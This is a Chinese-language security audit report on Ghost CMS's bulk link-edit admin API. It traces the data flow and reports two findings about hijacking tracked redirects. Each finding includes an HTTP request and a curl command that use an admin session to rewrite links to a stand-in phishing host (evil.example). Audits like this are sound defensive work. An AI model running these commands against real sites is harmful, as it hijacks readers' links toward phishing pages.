# 接口审计报告

## 1. 审计入口
- 审计函数：`api.links.bulkEdit`
- 路由/URL：`PUT /ghost/api/admin/links/bulk`
- 文件位置：
  - [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):383
  - [links.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/links.js):24
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 查询参数 | `filter` | Query string | NQL string | 是 | 必填，指定旧链接与 post |
| 请求体 | `bulk.action` | JSON body | `updateLink` | 是 | 唯一允许动作 |
| 请求体 | `bulk.meta.link.to` | JSON body | URL string | 是 | 新跳转目标 |
| 请求头 | `Authorization` | Header | `Ghost <jwt>` | 是 | integration token 不在 allowlist |

## 3. 数据流分析
1. 路由在 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):383 注册：`router.put('/links/bulk', mw.authAdminApi, http(api.links.bulkEdit));`
2. `links` 不在 integration token allowlist，因此 integration token 路径会被拒绝。
3. endpoint 在 [links.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/links.js):24：
   - 要求 `action='updateLink'`
   - 要求 `filter`
   - 调用 `linkTrackingService.service.bulkEdit(frame.data.bulk, frame.options)`
4. `bulkEdit()` 在 [link-click-tracking-service.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/link-tracking/link-click-tracking-service.js):178：
   - 仅支持 `updateLink`
   - 转入 `#updateLinks(data, options)`
5. `#updateLinks()` 在同文件 135 行附近：
   - 解析 filter，要求同时包含 `post_id` 和旧 `to` URL
   - 将旧 URL 标准化为相对形式匹配
   - 根据新 URL 继承旧链接 `ref` 参数，并对站内链接追加 `attribution_type=post` / `attribution_id=<postId>`
   - 查出匹配 link IDs
   - 通过 repository `updateLinks()` 批量写入 redirects 表

## 4. 漏洞列表

### 漏洞 1: 后台会话可批量重写内容跳转目标，形成高价值存储型开放重定向/钓鱼链路
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  该接口本质上是批量修改已投放 link redirect 的目标地址。拥有后台会话或 staff token 的攻击者可以把历史内容、邮件中的跟踪链接统一改写到恶意域名，实现内容链路劫持。
- 漏洞触发数据流：
  `PUT /ghost/api/admin/links/bulk?filter=...`
  -> `api.links.bulkEdit`
  -> `linkTrackingService.bulkEdit`
  -> `#updateLinks`
  -> `getFilteredIds(filter)`
  -> `LinkRedirect.bulkEdit(... redirects.to = newTarget ...)`
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/links/bulk?filter=post_id:'64f0post0123456789abcde'+to:'https://old.example/path' HTTP/1.1
Host: target
Cookie: ghost-admin-api-session=...
Content-Type: application/json

{
  "bulk": {
    "action": "updateLink",
    "meta": {
      "link": {
        "to": "https://evil.example/phish"
      }
    }
  }
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X PUT \
  -H 'Cookie: ghost-admin-api-session=SESSION' \
  -H 'Content-Type: application/json' \
  "https://target/ghost/api/admin/links/bulk?filter=post_id:'64f0post0123456789abcde'+to:'https://old.example/path'" \
  --data '{"bulk":{"action":"updateLink","meta":{"link":{"to":"https://evil.example/phish"}}}}'
```
- 影响：
  可把历史邮件、内容页和重定向短链统一改写到恶意站点，破坏范围大且隐蔽。
- 利用前提：
  需要后台会话或 staff token。
- 现有防护：
  integration token 被拒绝；filter 格式必须合法。
- 绕过/失败原因分析：
  风险来自接口能力本身，不是过滤器语法问题。

### 漏洞 2: 新链接会继承旧 `ref` 并自动追加 attribution，扩大恶意跳转链的可信度
- 结论：存在
- 漏洞等级：中高
- 漏洞原理：
  `#getRedirectLinkWithAttribution()` 会保留旧链接的 `ref` 参数，并对站内链接追加 attribution 参数。这让被劫持后的链接在形态上更接近正常业务链接，提升钓鱼欺骗性。
- 漏洞触发数据流：
  oldLink/newLink/postId
  -> `#getRedirectLinkWithAttribution()`
  -> 保留 `ref`
  -> 对站内链接添加 attribution
  -> 持久化到 redirects
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/links/bulk?filter=post_id:'64f0post0123456789abcde'+to:'https://old.example/path?ref=newsletter' HTTP/1.1
Host: target
Cookie: ghost-admin-api-session=...
Content-Type: application/json

{
  "bulk": {
    "action": "updateLink",
    "meta": {
      "link": {
        "to": "https://evil.example/login"
      }
    }
  }
}
```
- 漏洞利用脚本或命令行：
```bash
curl -i -X PUT \
  -H 'Cookie: ghost-admin-api-session=SESSION' \
  -H 'Content-Type: application/json' \
  "https://target/ghost/api/admin/links/bulk?filter=post_id:'64f0post0123456789abcde'+to:'https://old.example/path?ref=newsletter'" \
  --data '{"bulk":{"action":"updateLink","meta":{"link":{"to":"https://evil.example/login"}}}}'
```
- 影响：
  增加恶意重定向被用户信任和点击的概率。
- 利用前提：
  需要后台访问权限。
- 现有防护：
  新 URL 需要能被 `URL()` 正常解析。
- 绕过/失败原因分析：
  这属于设计层副作用，不是简单输入校验能缓解的。

## 5. 待验证点
- 是否允许把目标改为任意外域，还是存在额外域名限制。

## 6. 结论
这是内容链路里非常高价值的批量改写接口。integration token 默认不可达，但后台会话一旦失陷，攻击面很大。
